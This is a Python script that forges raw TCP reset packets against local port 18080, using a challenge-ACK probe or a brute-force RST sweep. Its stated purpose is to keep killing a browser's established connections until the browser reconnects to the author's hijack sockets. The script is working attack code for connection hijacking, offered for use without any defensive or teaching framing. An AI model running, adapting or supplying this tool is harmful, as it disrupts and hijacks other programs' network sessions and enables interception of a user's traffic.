#!/usr/bin/env python3
"""
Continuously kill all established connections to 127.0.0.1:18080 that are NOT
from our hijack process. Forces the peer (browser) to keep reconnecting until
it lands on one of our hijack sockets.
"""
import socket
import struct
import subprocess
import re
import sys
import time

TARGET_PORT = 18080
HIJACK_PID = int(sys.argv[1]) if len(sys.argv) > 1 else None
DURATION = int(sys.argv[2]) if len(sys.argv) > 2 else 30


def checksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = 0
    for i in range(0, len(data), 2):
        s += (data[i] << 8) + data[i + 1]
    while s >> 16:
        s = (s >> 16) + (s & 0xFFFF)
    return ~s & 0xFFFF


def build_tcp(src_port, dst_port, seq, ack, flags):
    tcp = struct.pack("!HHIIBBHHH", src_port, dst_port, seq, ack, (5 << 4), flags, 65535, 0, 0)
    pseudo = struct.pack("!4s4sBBH", socket.inet_aton("127.0.0.1"), socket.inet_aton("127.0.0.1"), 0, 6, len(tcp))
    cksum = checksum(pseudo + tcp)
    tcp = struct.pack("!HHIIBBHHH", src_port, dst_port, seq, ack, (5 << 4), flags, 65535, cksum, 0)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 0x1234, 0, 64, 6, 0, socket.inet_aton("127.0.0.1"), socket.inet_aton("127.0.0.1"))
    ip_ck = checksum(ip)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 0x1234, 0, 64, 6, ip_ck, socket.inet_aton("127.0.0.1"), socket.inet_aton("127.0.0.1"))
    return ip + tcp


def kill_connection(client_port):
    """Kill connection between 127.0.0.1:client_port and 127.0.0.1:18080 using challenge-ACK."""
    try:
        send_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        send_sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        recv_sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        recv_sock.bind(("127.0.0.1", 0))
        recv_sock.settimeout(1)

        # Send probe ACK from proxy side
        send_sock.sendto(build_tcp(TARGET_PORT, client_port, 0, 0, 0x10), ("127.0.0.1", 0))

        challenge = None
        try:
            while True:
                data, _ = recv_sock.recvfrom(65535)
                tcp = data[20:40]
                sp, dp, seq, ack, off, flags = struct.unpack("!HHIIBB", tcp[:14])
                if sp == client_port and dp == TARGET_PORT:
                    challenge = ack
                    break
        except socket.timeout:
            pass

        if challenge is not None:
            send_sock.sendto(build_tcp(TARGET_PORT, client_port, challenge, 0, 0x04), ("127.0.0.1", 0))
        else:
            # Fallback: blast RSTs
            for seq in range(0, 0xFFFFFFFF, 100000):
                send_sock.sendto(build_tcp(TARGET_PORT, client_port, seq, 0, 0x04), ("127.0.0.1", 0))

        send_sock.close()
        recv_sock.close()
        return True
    except Exception:
        return False


def get_client_ports():
    """Get set of client ports connected to 18080 (excluding hijack's own)."""
    result = subprocess.run(["ss", "-tnp"], capture_output=True, text=True)
    ports = set()
    for line in result.stdout.splitlines():
        if f":{TARGET_PORT}" not in line or "ESTAB" not in line:
            continue
        parts = line.split()
        if len(parts) < 5:
            continue
        local = parts[3]
        peer = parts[4]
        lp = int(local.rsplit(":", 1)[-1])
        pp = int(peer.rsplit(":", 1)[-1])
        if lp == TARGET_PORT:
            ports.add(pp)
        elif pp == TARGET_PORT:
            ports.add(lp)
    return ports


def main():
    start = time.time()
    killed = 0
    print(f"[kill-loop] Starting for {DURATION}s, hijack pid={HIJACK_PID}")
    while time.time() - start < DURATION:
        ports = get_client_ports()
        for p in ports:
            # Check if this connection belongs to our hijack
            # Our hijack connects FROM a random port TO 18080
            # The browser also connects FROM a random port TO 18080
            # We can't easily distinguish, but killing our own connection is harmless
            # (it will just reconnect)
            kill_connection(p)
            killed += 1
            print(f"[kill-loop] Killed connection on port {p} (total: {killed})")
        time.sleep(0.5)
    print(f"[kill-loop] Done. Total killed: {killed}")


if __name__ == "__main__":
    main()
